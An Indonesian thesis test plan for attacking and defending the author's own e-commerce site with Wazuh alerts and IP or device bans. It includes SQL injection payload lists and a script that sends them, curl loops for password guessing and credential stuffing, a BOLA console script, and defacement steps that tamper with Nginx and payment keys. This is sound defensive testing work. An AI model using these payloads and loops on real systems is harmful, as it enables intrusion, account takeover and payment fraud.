| Lapisan | Tools | Parameter |
|---|---|---|
| Pencegahan utama | **Prisma ORM** memakai *parameterized query*: input selalu diperlakukan sebagai data, bukan perintah SQL | Tidak ada penggabungan string ke query |
| Pemantauan | Deteksi pola SQL di middleware (query URL, di-decode dulu) dan API (`detectSQLi`) → 400 | Pola: `UNION…SELECT`, `OR 1=1`, `--`, `SLEEP()`, dll. |
| Respons | Rule Wazuh **110100** → Active Response | Blokir IP 1800 detik + ban perangkat 30 menit |

**Deteksi dan respons.** `sql_injection_attempt` → rule 110100 → Nginx `deny` → 403.

**Langkah uji.**

1. PENGUJI catat IP dan waktu: `date -Is; curl -4 -s https://checkip.amazonaws.com`. Buka halaman utama di browser uji (cookie perangkat terpasang).
2. Kirim serangan (pilih salah satu):

   ```bash
   curl -i --get --data-urlencode "search=' OR 1=1 --" https://saladinshop.duckdns.org/api/products
   ```

   atau di browser: `https://saladinshop.duckdns.org/products?q=1 UNION SELECT password FROM users`
   **Hasil:** **400**. Catat `x-request-id`.
3. ADMIN:

   ```bash
   # EC2 App
   grep -E '"event_type":"(sql_injection_attempt|device_banned)"' ~/ecommerce-security/runtime-logs/security_events.log | tail -n 3 | cut -c1-230
   read -r -p "IP penguji: " IP_UJI
   sudo grep -nF -- "deny $IP_UJI;" /etc/nginx/conf.d/90-saladinshop-blocklist.conf
   sudo tail -n 3 /var/ossec/logs/saladinshop-active-response.log
   # EC2 Wazuh
   sudo grep -F '"id":"110100"' /var/ossec/logs/alerts/alerts.json | tail -n 2 | cut -c1-230
   ```

4. Telegram masuk. PENGUJI buka halaman utama → **403**.
5. **Varian VPN:** nyalakan VPN, buka halaman utama dengan **browser yang sama** → tetap **403** (ban perangkat). Dashboard: Device & Akun Ban menandai "IP berubah".

**Kumpulan payload uji (lebih realistis).** Supaya pengujian tidak terkesan hanya satu payload sederhana, kirim beberapa kategori payload berikut dari IP uji ke parameter pencarian (`/api/products?search=` atau `/products?q=`). Di sistem ini semuanya tetap ditolak **400** (Prisma memisahkan data dari perintah + deteksi pola), tetapi kumpulan ini membuktikan deteksi tahan terhadap variasi dan penyamaran. Kumpulan yang sama dipakai pada perbandingan Wazuh aktif/nonaktif (Lampiran F).

| Kategori | Contoh payload |
|---|---|
| Boolean / auth bypass | `' OR 1=1 -- -` , `admin' -- -` , `') OR ('1'='1` |
| UNION (ekstraksi data) | `' UNION SELECT NULL,email,password FROM users -- -` |
| Error-based | `' AND CAST((SELECT version()) AS int) -- -` |
| Blind boolean | `' AND 1=1 -- -` vs `' AND 1=2 -- -` (kalau hasilnya beda = rentan) |
| Blind time-based | `' AND 1=(SELECT 1 FROM pg_sleep(5)) -- -` (kalau ada jeda 5 dtk = rentan) |
| Stacked query | `'; SELECT pg_sleep(5) -- -` |
| Penyamaran | huruf campur `' UnIoN SeLeCt 1 -- -` ; komentar sisip `'/**/OR/**/1=1 -- -` ; URL-encode ganda `%2527%2520OR%25201%253D1` |

Jalankan seluruh daftar sekaligus dengan skrip kecil ini dari terminal Kali:

```python
# uji-sqli.py — kirim daftar payload ke aplikasi sendiri (pengujian skripsi).
import urllib.parse, urllib.request, urllib.error, time
BASE = "https://saladinshop.duckdns.org/api/products"
payloads = [
    "' OR 1=1 -- -",
    "admin' -- -",
    "') OR ('1'='1",
    "' UNION SELECT NULL,email,password FROM users -- -",
    "' AND CAST((SELECT version()) AS int) -- -",
    "' AND 1=1 -- -",
    "' AND 1=2 -- -",
    "' AND 1=(SELECT 1 FROM pg_sleep(5)) -- -",
    "'; SELECT pg_sleep(5) -- -",
    "' UnIoN SeLeCt 1 -- -",
    "'/**/OR/**/1=1 -- -",
]
for p in payloads:
    url = BASE + "?search=" + urllib.parse.quote(p)
    t0 = time.time()
    try:
        code = urllib.request.urlopen(url, timeout=15).status
    except urllib.error.HTTPError as e:
        code = e.code
    except Exception as e:
        code = type(e).__name__
    print(f"{code}\t{round(time.time()-t0,2)}s\t{p}")
    time.sleep(1)
```

Dengan Wazuh **aktif**, payload pertama sudah memicu rule 110100 dan blokir IP, sehingga payload berikutnya dijawab **403** oleh Nginx — ini justru bukti pengurungan bekerja. Dengan Wazuh **nonaktif**, seluruh daftar dijawab **400** tanpa blokir, dan uji *time-based* tidak menimbulkan jeda (bukti tidak rentan).

**Bukti identitas: mengapa VPN di browser yang sama tetap terblokir, tetapi browser lain lolos.**

Lakukan **Prosedur Bukti Identitas (Lampiran D)** segera setelah penyerang terblokir. Hasil yang diharapkan:

| Percobaan | IP | Cookie `sv_did` | Hasil | Penyebabnya |
|---|---|---|---|---|
| 1. Chrome, tanpa VPN | IP-A | cookie-1 | **403 dari Nginx** | IP-A ada di daftar `deny` |
| 2. Chrome yang sama + VPN | IP-B | cookie-1 (sama) | **403 dari middleware** | Perangkat cookie-1 sedang diban di database |
| 3. Firefox atau incognito + VPN | IP-B | cookie-2 (baru) | **200 (lolos)** | IP-B dan cookie-2 belum pernah tercatat |
| 4. Firefox atau incognito, tanpa VPN | IP-A | cookie-2 | **403 dari Nginx** | IP-A masih diblokir |

Pesan dari tabel ini: **yang dikenali server adalah cookie dan IP, bukan orangnya**. Percobaan 2 ditolak karena cookie yang sama, percobaan 3 lolos karena kedua identitasnya baru.

**Penjelasan untuk dosen.** "SQL injection terjadi karena input dicampur dengan perintah SQL. Di sistem ini, pencegahan utamanya Prisma yang memisahkan data dari perintah. Deteksi pola menjadi lapisan pemantauan, sehingga percobaannya tercatat, Wazuh memblokir IP selama 30 menit, dan perangkatnya ikut dibatasi."

---

### S02 — Web Defacement

**Apa dan kenapa bisa terjadi.** Defacement yang sebenarnya mengubah halaman yang **dikirim server ke semua pengunjung**, bukan tampilan di browser sendiri. *Inspect element* hanya mengubah salinan di browser pelakunya dan hilang saat di-refresh, jadi itu bukan defacement. Untuk mengubah yang dikirim server, pelaku harus bisa menulis ke server. Di skenario ini penyerang dianggap **sudah memperoleh akses tulis ke server**, misalnya karena kunci SSH atau kata sandi akun pengelola bocor. Cara masuknya tidak diuji. Yang diuji: perubahan file terdeteksi, file dan akun yang dipakai dikenali, dan file bisa dipulihkan. Akses penyerang disimulasikan dengan akun uji **pengelola2** (kunci SSH sendiri dan `sudo`).

**Rantai sebab-akibat.**

| Tahap | Penjelasan |
|---|---|
| **Sebab** | Akses server dibagi ke lebih dari satu orang. Orang yang punya `sudo` bisa mengubah file apa pun |
| **Yang dilakukan pelaku** | **V1:** mengubah konfigurasi Nginx supaya halaman utama menampilkan promosi judi online. **V2:** mengganti kunci Midtrans di `.env` dengan kunci miliknya |
| **Akibat bila tidak dijaga** | V1: kepercayaan pelanggan hilang dan nama toko dipakai untuk promosi judi. V2: pelanggan tetap belanja seperti biasa, tetapi uangnya masuk ke akun Midtrans pelaku. V2 tidak terlihat dari tampilan, jadi bisa berlangsung lama |
| **Titik pemutus di sistem ini** | FIM dengan **whodata** pada file yang berdampak langsung, alert ke server Wazuh terpisah, Telegram yang menyebut file yang berubah (user dan program tercatat di alert Wazuh), lalu admin memulihkan file dan mencabut akses pelaku |

**Kenapa tidak diblokir IP.** Pelaku masuk dengan kunci SSH yang sah, biasanya lewat Tailscale atau IP admin. Blokir IP tidak menghentikannya dan bisa mengunci admin sendiri. Respons yang tepat adalah **mencabut akses akunnya**.

**Lapisan utama dan parameternya.**

| Lapisan | Kenapa lapisan ini | Tools | Parameter dan artinya |
|---|---|---|---|
| 7 Aplikasi | Yang dirusak adalah file aplikasi web: konfigurasi Nginx (tampilan toko) dan `.env` (kunci pembayaran). Ini bukan lalu lintas jaringan, jadi tidak ada IP yang perlu diblokir | Wazuh FIM (syscheck) mode whodata, auditd, n8n, Telegram | Dipantau: `/etc/nginx`, `.env`, `docker-compose.aws.yml`, `Dockerfile`; whodata = alert menyebut akun dan proses pelaku; rule **110200 / 110201 / 110202** level 12 (file diubah / ditambah / dihapus) |

Lapisan 3 tidak dipakai: perubahan dilakukan lewat SSH, bukan HTTP yang disaring Nginx, jadi responsnya pemulihan file dan pencabutan akses akun, bukan blokir IP.

**Langkah uji.** Siapkan bagian 2.2 lebih dulu (whodata aktif, akun `pengelola2` ada). Simpan cadangan **di luar folder yang dipantau**, karena file baru di `/etc/nginx` ikut memicu alert.

**Persiapan (sebagai `ubuntu`, sekali):**

Di Ubuntu, file di `sites-enabled` biasanya **symlink** ke `sites-available`. `cp -a` biasa hanya menyalin symlink-nya, sehingga "cadangan" ikut berubah saat file asli diedit dan pemulihan tidak mengembalikan apa-apa. Karena itu dipakai `cp -aL`, yang menyalin **isi** file asli. Alert FIM juga akan menyebut path file asli (`/etc/nginx/sites-available/...`).

```bash
sudo ls -l /etc/nginx/sites-enabled/    # file situs toko: ecommerce-skripsi (symlink ke sites-available)
readlink -f /etc/nginx/sites-enabled/ecommerce-skripsi   # file asli; biasanya di sites-available
sudo install -d -m 700 /root/s02-backup
sudo cp -aL /etc/nginx/sites-enabled/ecommerce-skripsi /root/s02-backup/ecommerce-skripsi
sudo head -n 5 /root/s02-backup/ecommerce-skripsi    # harus berisi konfigurasi, bukan kosong
sudo cp -a /home/ubuntu/ecommerce-security/.env /root/s02-backup/env.bak
```

**V1: tampilan judi online (pelaku `pengelola2`, dari laptop Kali).** Pelaku membawa halaman judolnya sendiri dari laptopnya lalu mengunggahnya lewat SSH. Admin tidak terlibat sama sekali; satu-satunya yang disiapkan admin sebelumnya adalah cadangan rutin di atas.

1. **Di Kali, siapkan halaman pelaku.** Bahan halamannya ada di repo (`scripts/uji-s02-deface.html`). Buka file itu di laptop Windows (Notepad), tekan Ctrl+A lalu Ctrl+C. Di terminal Kali:

   ```bash
   mkdir -p ~/s02
   cat > ~/s02/index.html
   ```

   Klik kanan → Paste, tekan Enter, lalu **Ctrl+D** untuk menyimpan. Cek: `head -n 3 ~/s02/index.html` harus diawali `<!doctype html>`. (Kalau Kali punya folder bersama dengan Windows, cukup salin filenya ke `~/s02/index.html`.)

2. **Unggah ke server sebagai pengelola2:**

   ```bash
   scp -i ~/.ssh/pengelola2_uji ~/s02/index.html pengelola2@100.85.200.42:~/index.html
   ```

3. **Masuk dan pasang halaman** (`ssh -i ~/.ssh/pengelola2_uji pengelola2@100.85.200.42`):

   ```bash
   date -Is
   sudo mkdir -p /var/www/s02-deface
   sudo cp ~/index.html /var/www/s02-deface/index.html
   sudo nano /etc/nginx/sites-available/ecommerce-skripsi   # file asli, bukan symlink di sites-enabled
   ```

Halaman tiruan meniru halaman promosi judi online: banner "defaced by pengelola2", logo, tombol DAFTAR, *jackpot* berjalan, dan daftar game. Semua nama dan angka fiktif, tombolnya tidak ke mana-mana, tidak memuat file dari luar, dan di bagian bawah ada keterangan bahwa ini halaman tiruan untuk skripsi. Folder `/var/www` dan home pengelola2 tidak dipantau FIM, jadi alert baru muncul saat **konfigurasi Nginx** diubah, yaitu saat tampilan toko benar-benar dibelokkan.

`ecommerce-skripsi` adalah **nama file konfigurasi Nginx milik toko** (hasil `ls -l /etc/nginx/sites-enabled/`), yang merupakan symlink ke `/etc/nginx/sites-available/ecommerce-skripsi`. Ini bukan nama situs judi.

Di dalam blok `server { ... }` yang melayani HTTPS, tambahkan **sebelum** `location /`:

```nginx
location = / {
    root /var/www/s02-deface;
    try_files /index.html =404;
}
```

```bash
sudo nginx -t && sudo systemctl reload nginx
```

**Hasil:** halaman utama toko menampilkan halaman tiruan judi online untuk semua pengunjung. Di Wazuh muncul alert **110200** untuk file situs Nginx dengan `login_user` = **pengelola2** dan proses `nano`, beserta baris yang ditambahkan (`report_changes`). Telegram masuk.

**V2: kunci Midtrans (sebagai `pengelola2`).**

```bash
date -Is
sudo nano /home/ubuntu/ecommerce-security/.env
```

Ganti nilai `MIDTRANS_SERVER_KEY` dan `MIDTRANS_CLIENT_KEY` (dan `NEXT_PUBLIC_MIDTRANS_CLIENT_KEY` kalau ada) dengan **nilai uji**, misalnya `SB-Mid-server-UJI-PELAKU`, atau kunci dari **akun Sandbox kedua**. **Jangan restart kontainer**, karena deteksi terjadi saat file disimpan dan toko tetap aman.

**Hasil:** alert **110200** untuk `.env` dengan `login_user` = **pengelola2**. **Isi kunci tidak muncul** di alert karena `.env` tanpa `report_changes`. Telegram masuk.

**ADMIN: bukti di EC2 Wazuh.**

```bash
sudo grep -F '"path":"/etc/nginx' /var/ossec/logs/alerts/alerts.json | tail -n 1 | python3 -m json.tool | grep -E '"id"|"path"|"name"|"login_user"'
sudo grep -F 'ecommerce-security/.env' /var/ossec/logs/alerts/alerts.json | tail -n 1 | python3 -m json.tool | grep -E '"id"|"path"|"name"|"login_user"'
```

**Pemulihan (sebagai `ubuntu`, setiap selesai satu varian; tunggu sampai percobaan berstatus TP dulu):**

```bash
sudo cp /root/s02-backup/ecommerce-skripsi "$(readlink -f /etc/nginx/sites-enabled/ecommerce-skripsi)"
sudo nginx -t && sudo systemctl reload nginx
sudo cp -a /root/s02-backup/env.bak /home/ubuntu/ecommerce-security/.env
sudo rm -rf /var/www/s02-deface
```

Cek: halaman utama normal kembali. Akun pengelola2 **tetap aktif** karena dipakai lagi pada ulangan berikutnya.

**Pencabutan akses (cukup diperagakan sekali, sudah dilakukan 5 Desember 2026):** `sudo usermod -L -e 1 pengelola2` lalu `sudo pkill -KILL -u pengelola2`; login pengelola2 ditolak dengan pesan *Your account has expired*. Aktifkan lagi dengan `sudo usermod -U -e '' pengelola2`.

**Cek deploy sah (bukan bagian metrik).** Sebagai `ubuntu`, jalankan deploy biasa (`git pull` yang hanya mengubah `src`). **Tidak ada** alert FIM dan tidak ada Telegram.

**Hasil uji pendahuluan (1 November 2026, sebelum whodata):** penambahan file uji memicu **110201** pukul 16:11:34 dan perubahan isinya memicu **110200** pukul 16:12:02, kurang dari 1 detik setelah perubahan. Alert mencatat ukuran, hash sebelum/sesudah, dan isi perubahan. MITRE T1565.001. PCI DSS v4.0.1 Req. 11.5.2 (hal. 286) mewajibkan deteksi perubahan tanpa izin pada file penting.

**Batasan.** FIM di host tidak melihat isi kontainer yang sedang berjalan (mitigasi: `read_only: true` pada kontainer, belum diterapkan). Pelaku dengan `root` bisa mematikan Wazuh Agent, tetapi manager di EC2 Wazuh mencatat agent terputus. Kode jahat yang masuk lewat repositori Git ter-deploy seperti perubahan sah. Pertahanannya review kode dan pengamanan akun GitHub.

**Penjelasan untuk dosen.** "Defacement butuh akses tulis ke server. Saya menganggap penyerang sudah mendapat akses itu, misalnya dari kunci SSH yang bocor; cara masuknya di luar cakupan. Saya pantau file yang langsung berdampak: konfigurasi Nginx untuk tampilan, `.env` untuk kunci pembayaran. Dengan whodata, alert menyebut akun yang login, bukan hanya file yang berubah. Responsnya bukan blokir IP, karena perubahan dilakukan lewat SSH, bukan HTTP, tetapi pemulihan file dan pencabutan akses akun yang dipakai."

---

### S03 — Brute Force (customer dan admin)

**Apa dan kenapa bisa terjadi.** Penyerang mencoba banyak password pada **satu akun** sampai ada yang cocok. Ini bisa berhasil bila login tidak membatasi percobaan dan password pengguna lemah. Akar masalahnya: **tidak ada batas percobaan dan tidak ada pemantauan pola**.

**Fokus skenario: skrip saja.** *Brute force* nyata dijalankan dengan alat otomatis (curl, Hydra, Python dari Kali), jadi skenario ini hanya menguji tebakan password dengan **skrip dari terminal**. Skrip dikenali dari jejak teknisnya: permintaan login **tanpa token Turnstile yang sah**. Browser asli selalu lolos Turnstile, skrip tidak.

| Cara | Respons | Rule |
|---|---|---|
| 3 permintaan login tanpa token Turnstile ke **akun yang sama** dalam 5 menit | **Blokir IP 30 menit + Telegram** | **110306** (admin **110307**) |

**Pengaman pendukung (tidak diuji).** Salah password lewat browser tetap ditahan aplikasi: 5 kali gagal dalam 15 menit membuat login dikunci 15 menit (CIS Microsoft Windows 11 Enterprise Benchmark v5.1.0 butir 1.2.1, 1.2.2, 1.2.4), rule 110301/110303 hanya dicatat. Ini fungsi bawaan untuk pelanggan yang lupa password, bukan varian uji.

**Di balik layar saat uji.**

| Langkah uji | Yang terjadi di dalam sistem | Bukti |
|---|---|---|
| curl tanpa token Turnstile | Aplikasi menolak **403** sebelum memeriksa password, menulis `user_login_bot_attempt` (rule 110304) beserta `account_ref` (penanda email). Kejadian ke-3 ke akun yang sama dalam 5 menit memicu **110306** | Alert 110306, Telegram, `deny` di Nginx |

**Lapisan utama dan parameternya.**

| Lapisan | Kenapa lapisan ini | Tools | Parameter dan artinya |
|---|---|---|---|
| 7 Aplikasi | Tebakan password dikirim lewat form login. Ada-tidaknya token Turnstile hanya bisa diperiksa aplikasi | Turnstile, Wazuh | Login tanpa token → **403**, rule 110304 / 110305 per kejadian |
| 3 Jaringan | Login tanpa token Turnstile pasti dari skrip, jadi sumbernya ditahan berdasarkan IP | Active Response, Nginx `deny` | **3** kejadian ke akun yang sama dalam **300 detik** → rule **110306 / 110307** level 12 / 13 → blokir **1800 detik** + Telegram |

**Langkah uji (terminal Kali).**

1. Tekan **Mulai** (S03, Serangan, `ulangan N`, IP publik Kali).
2. Di terminal Kali, siapkan file kamus lalu jalankan:

   ```bash
   printf 'tebakan1\ntebakan2\ntebakan3\ntebakan4\ntebakan5\n' > kamus.txt
   while read -r p; do
     curl -s -o /dev/null -w "%{http_code}\n" -X POST https://saladinshop.duckdns.org/api/auth/login \
       -H "Content-Type: application/json" \
       -d "{\"email\":\"akun.uji@example.com\",\"password\":\"$p\"}"
   done < kamus.txt
   ```

   Hasil: **403** (Turnstile gagal). Setelah permintaan ke-3, Wazuh memicu **110306** dan IP Kali diblokir, jadi permintaan berikutnya juga 403 tetapi dari Nginx.
3. Hasil **TP** muncul sendiri dengan rule **110306**, Telegram ✓ dan Blokir ✓.
4. Untuk admin: ganti URL menjadi `https://saladinshop.duckdns.org/api/admin/login` → rule **110307**.
5. Sebelum uji berikutnya, **tunggu blokir habis sendiri (30 menit)** atau **pakai IP lain** (ganti server VPN). Jangan buka blokir manual dari dashboard: blokir baru untuk IP yang sama akan diabaikan selama timer lama masih berjalan (lihat aturan umum di atas).

**Penjelasan untuk dosen.** "Brute force nyata dijalankan dengan skrip, jadi skenario saya fokus ke skrip. Login dari skrip tidak membawa token Turnstile, sesuatu yang tidak mungkin terjadi dari browser biasa, sehingga langsung ditolak 403 sebelum password diperiksa. Tiga permintaan seperti itu ke akun yang sama dalam 5 menit memicu rule 110306 dan IP diblokir 30 menit. Salah password dari browser tetap ditahan penguncian login 15 menit sesuai CIS Benchmark, tetapi itu fungsi bawaan untuk pelanggan yang lupa password, bukan skenario uji. Kalau akunnya berbeda-beda, itu credential stuffing dan ditangkap rule lain, 110402."

---

### S04 — Credential Stuffing

**Apa dan kenapa bisa terjadi.** Banyak orang memakai password yang sama di banyak situs. Penyerang membawa daftar email dan password hasil kebocoran situs lain, lalu mencobanya ke banyak akun, **masing-masing sekali**. Pembatas per akun tidak terpicu karena tiap akun hanya dicoba satu kali. Akar masalahnya: **pemakaian ulang password** ditambah **tidak ada pemantauan lintas akun**.

**Fokus skenario: skrip saja.** Serangan nyata memakai daftar kredensial berukuran besar yang dijalankan dengan skrip, jadi skenario ini hanya menguji varian **skrip dari terminal**.

| Cara | Respons | Rule |
|---|---|---|
| Daftar kredensial (email berbeda-beda) dicoba dengan skrip tanpa token Turnstile | **Blokir IP 30 menit + Telegram** | **110402** |

**Pengaman pendukung (tidak diuji).** Login gagal ke 5 email berbeda dari 1 IP dalam 15 menit lewat browser membuat login dari IP itu dikunci 15 menit (rule 110400, hanya dicatat). Ini fungsi bawaan, bukan varian uji.

**Di balik layar saat uji.**

| Langkah uji | Yang terjadi di dalam sistem | Bukti |
|---|---|---|
| Skrip daftar kredensial | Setiap permintaan ditolak 403 karena tanpa token Turnstile (`user_login_bot_attempt` dengan `account_ref` yang berbeda-beda). Kejadian ke-3 dalam 5 menit memicu **110402** | Rule **110402**, Telegram, `deny` |

**Langkah uji (terminal Kali).**

1. Tekan **Mulai** (S04, Serangan, `ulangan N`).
2. Buat daftar kredensial uji dan jalankan:

   ```bash
   printf 'a1@example.com:salah1\na2@example.com:salah2\na3@example.com:salah3\na4@example.com:salah4\n' > kredensial.txt
   while IFS=: read -r e p; do
     curl -s -o /dev/null -w "%{http_code}\n" -X POST https://saladinshop.duckdns.org/api/auth/login \
       -H "Content-Type: application/json" -d "{\"email\":\"$e\",\"password\":\"$p\"}"
   done < kredensial.txt
   ```

   Hasil: **403** semua. Rule **110402**, Telegram, IP Kali diblokir 30 menit.
3. Hasil **TP** muncul sendiri dengan rule **110402**, Telegram ✓, Blokir ✓. Kalau yang muncul 110306, berarti email di daftar sama semua; perbaiki daftarnya.
4. Sebelum uji berikutnya, tunggu blokir habis sendiri (30 menit) atau pakai IP lain, sama seperti S03.

**Batasan.** Korelasi dihitung per IP. Penyerang yang memutar IP setiap percobaan tidak dijamin terkena rule 110402, tetapi setiap login dari skrip tetap ditolak Turnstile.

**Lapisan utama dan parameternya.**

| Lapisan | Kenapa lapisan ini | Tools | Parameter dan artinya |
|---|---|---|---|
| 7 Aplikasi | Daftar email dan password curian dicoba di form login. Ada-tidaknya token Turnstile dan perbedaan akun (`account_ref`) hanya terlihat di aplikasi | Turnstile, Wazuh | Login tanpa token → **403**, rule 110304 per kejadian |
| 3 Jaringan | Skrip tidak membawa token Turnstile, jadi IP sumbernya diblokir | Active Response, Nginx `deny` | 3 login tanpa token ke **akun yang berbeda** dalam 300 detik → rule **110402** level 12 → blokir **1800 detik** + Telegram. Bedanya dengan S03 (110306): S03 menebak satu akun, S04 mencoba banyak akun |

**Penjelasan untuk dosen.** "Credential stuffing memanfaatkan password yang dipakai ulang di banyak situs. Serangan nyata memakai skrip dengan daftar kredensial besar, jadi skenario saya fokus ke skrip. Skrip itu tidak membawa token Turnstile, sehingga setiap login ditolak 403, dan tiga login ke akun yang berbeda dalam 5 menit memicu rule 110402 lalu IP diblokir 30 menit. Wazuh membedakannya dari brute force lewat penanda email: brute force selalu ke akun yang sama (110306), credential stuffing ke akun yang berbeda-beda (110402)."

---

### S05 — BOLA (akses pesanan milik akun lain)

**Apa dan kenapa bisa terjadi.** *Broken Object Level Authorization* terjadi ketika API mengambil data berdasarkan ID di URL (kode pesanan) **tanpa memeriksa siapa pemiliknya**. Akun B yang sah bisa membaca pesanan akun A hanya dengan mengganti ID. Ini peringkat #1 di OWASP API Security Top 10 2023. Akar masalahnya: **pemeriksaan kepemilikan dilewatkan**.

**Rantai sebab-akibat.**

| Tahap | Penjelasan |
|---|---|
| **Sebab** | API mengambil pesanan berdasarkan kode di URL **tanpa memeriksa pemiliknya**, dan kode pesanan bisa diketahui (ditebak, bocor, atau dibagikan) |
| **Yang dilakukan penyerang** | Akun B yang sah login, lalu meminta pesanan akun A dengan mengganti kode pesanan |
| **Akibat bila tidak dijaga** | Data pesanan dan produk digital akun A terbaca atau berubah oleh orang lain |
| **Titik pemutus di sistem ini** | Query mensyaratkan **kode pesanan DAN pemilik = akun yang login**, sehingga hasilnya 404, sama dengan pesanan yang tidak ada. Percobaan berulang dideteksi, dan IP, perangkat, serta akun penyerang dibatasi |

**Di balik layar saat uji.**

| Langkah uji | Yang terjadi di dalam sistem | Bukti |
|---|---|---|
| Console akun B meminta pesanan A | Browser mengirim cookie sesi akun B. Server mencari `orderCode` **dan** `userId = B`, tidak menemukan apa pun | **404** tanpa data |
| Tiap percobaan | Event `unauthorized_object_access_attempt` | Alert rule **110500** |
| Percobaan ke-3 dalam 10 menit | Aplikasi mem-ban perangkat dan akun B, lalu `sessionVersion` dinaikkan sehingga sesi B keluar | 401/403, baris di Device & Akun Ban |
| Berulang dari IP yang sama | Rule korelasi memicu Active Response | Alert **110501**, `deny` |

**Lapisan utama dan parameternya.**

| Lapisan | Kenapa lapisan ini | Tools | Parameter dan artinya |
|---|---|---|---|
| 7 Aplikasi | Penyerang login dengan akunnya sendiri lalu mengganti kode pesanan di URL. Apakah pesanan itu miliknya hanya bisa diperiksa aplikasi | Prisma (`orderCode` + `userId`), Wazuh | Query pesanan mensyaratkan pemilik = akun yang login → **404** tanpa data; rule **110500** level 8 per kejadian |
| 3 Jaringan | Percobaan berulang berarti disengaja, jadi IP-nya ditahan | Active Response, Nginx `deny` | **3** kali dalam **300 detik** → rule **110501** level 12 → blokir **1800 detik** + Telegram; akun dan perangkat ikut dibatasi |

**Yang menutup akar masalah.**

| Lapisan | Tools | Parameter |
|---|---|---|
| Pencegahan utama | Setiap query pesanan memakai syarat **kode pesanan DAN pemilik = akun yang login**. Jika tidak cocok, jawabannya **404 tanpa data** (sama dengan pesanan yang tidak ada, supaya tidak membocorkan keberadaannya) | `where: { orderCode, userId }` |
| Deteksi | `unauthorized_object_access_attempt` → **110500**; berulang dari IP yang sama → **110501** | Panduan: 3 kali dalam 300 detik |
| Respons | Active Response (110501) + ban perangkat **dan akun** setelah 3 kali dalam 10 menit | Blokir IP 1800 detik, sesi akun B dicabut |

**Langkah uji.**

1. Siapkan **akun A** (punya pesanan sandbox, catat kode pesanannya) dan **akun B** (penyerang), di profil browser berbeda.
2. A membuka pesanannya sendiri → 200 (memastikan pesanan A ada).
3. PENGUJI login sebagai B, F12 → **Console** (bukan terminal), jalankan:

   ```javascript
   (async () => {
     const orderCodeA = 'GANTI_KODE_PESANAN_A';
     for (let attempt = 1; attempt <= 5; attempt++) {
       const r = await fetch('/api/user/orders/' + encodeURIComponent(orderCodeA),
         { credentials: 'same-origin', cache: 'no-store' });
       console.log({ attempt, status: r.status, requestId: r.headers.get('x-request-id'), time: new Date().toISOString() });
       if (r.status !== 404) break;
       await new Promise(res => setTimeout(res, 1500));
     }
   })();
   ```

   **Hasil:** **404** tanpa data pesanan A. Setelah ambang, request berikutnya 401/403 (sesi dicabut, perangkat diban, atau IP diblokir).
4. ADMIN: `grep -E 'unauthorized_object_access_attempt|device_banned|account_banned' ~/ecommerce-security/runtime-logs/security_events.log | tail -n 8 | cut -c1-230`. Alert **110500** dan **110501**, Telegram, deny, Device & Akun Ban menampilkan perangkat dan akun B.
5. **Varian VPN dan akun:** B nyalakan VPN, buka incognito, login sebagai B → **403 "Akun dibatasi sementara"**.

**Bukti identitas: IP, cookie perangkat, dan akun.**

Lakukan **Prosedur Bukti Identitas (Lampiran D)** setelah akun B terkena ban. Hasil yang diharapkan:

| Percobaan | IP | Cookie `sv_did` | Akun | Hasil | Penyebabnya |
|---|---|---|---|---|---|
| 1. Browser B, tanpa VPN | IP-A | cookie-1 | B | **403** | IP diblokir dan perangkat diban |
| 2. Browser yang sama + VPN | IP-B | cookie-1 (sama) | B | **403 dari middleware** | Perangkat cookie-1 diban |
| 3. Browser lain + VPN, **tanpa login** | IP-B | cookie-2 (baru) | — | **200 (lolos)** | Identitas baru, belum ada yang bisa dikenali |
| 4. Browser lain + VPN, **login akun B** | IP-B | cookie-2 | B | **403 "Akun dibatasi sementara"** | **Ban akun** berlaku di browser dan IP mana pun |

Baris 3 dan 4 menjelaskan kenapa ada **lapis ketiga (akun)**: cookie dan IP bisa diganti penyerang dengan mudah, tetapi akun yang dipakai untuk menyerang tetap sama.

**Penjelasan untuk dosen.** "BOLA terjadi kalau server percaya pada ID dari pengguna tanpa memeriksa pemiliknya. Di sistem ini setiap query pesanan mensyaratkan pemilik sama dengan akun yang login, sehingga akun B hanya dapat 404. Percobaan berulang terdeteksi Wazuh, IP diblokir, dan akun penyerang ikut dibatasi."

---

### S06 — Fake Order (checkout abuse)

**Apa dan kenapa bisa terjadi.** Checkout adalah alur bisnis yang tidak mengikat pembeli untuk membayar. Penyerang (atau bot) bisa membuat banyak pesanan tanpa membayar, menahan stok, dan membebani gateway pembayaran. Tidak ada celah teknis yang dibobol, sehingga WAF biasa sering tidak mendeteksinya. Akar masalahnya: **alur bisnis tanpa batas**. Rujukan: OWASP API6:2023 dan OWASP Automated Threats OAT-021.

**Rantai sebab-akibat.**

| Tahap | Penjelasan |
|---|---|
| **Sebab** | Checkout membuat pesanan tanpa mewajibkan pembayaran di awal, dan setiap pesanan menahan stok serta membuat transaksi di gateway |
| **Yang dilakukan penyerang** | Membuat banyak pesanan tanpa membayar, secara manual atau dengan bot |
| **Akibat bila tidak dijaga** | Stok tertahan sehingga pembeli sah kehabisan, dan gateway terbebani |
| **Titik pemutus di sistem ini** | Batas pesanan menunggu bayar (3 per akun, 5 per IP), kedaluwarsa 15 menit, Turnstile, dan pembatas laju Nginx. Checkout berulang **tanpa token Turnstile** hanya mungkin dari skrip, jadi pola itu diblokir; penolakan karena batas pesanan hanya dicatat karena pelanggan biasa pun bisa lupa membayar |

**Di balik layar saat uji.**

| Langkah uji | Yang terjadi di dalam sistem | Bukti |
|---|---|---|
| Pesanan ke-4 | `findPendingCheckoutLimit` menghitung 3 pesanan pending yang masih aktif, lalu menolak | **429** `ACTIVE_PENDING_LIMIT` |
| Pencatatan | Event `checkout_abuse` | Alert rule **110600** (tercatat di Wazuh). Penolakan berulang 3 kali dalam 10 menit memicu rule **110601**, juga hanya tercatat |
| Tanpa CAPTCHA | Verifikasi Turnstile gagal sebelum pesanan dibuat | 400, event `bot_order_attempt`, rule **110602** |
| Setelah 15 menit | Worker mengubah pesanan tak dibayar menjadi `expired` | Log worker |

**Lapisan utama dan parameternya.**

| Lapisan | Kenapa lapisan ini | Tools | Parameter dan artinya |
|---|---|---|---|
| 7 Aplikasi | Bot mengirim checkout berulang. Pembeda bot dan pembeli adalah token Turnstile di isi permintaan, dan itu diperiksa aplikasi | Turnstile, `checkout-abuse.ts`, Wazuh | Checkout tanpa token sah ditolak, rule **110602** level 6 per kejadian; maksimal 3 pesanan belum dibayar per akun dan 5 per IP (kedaluwarsa 15 menit) |
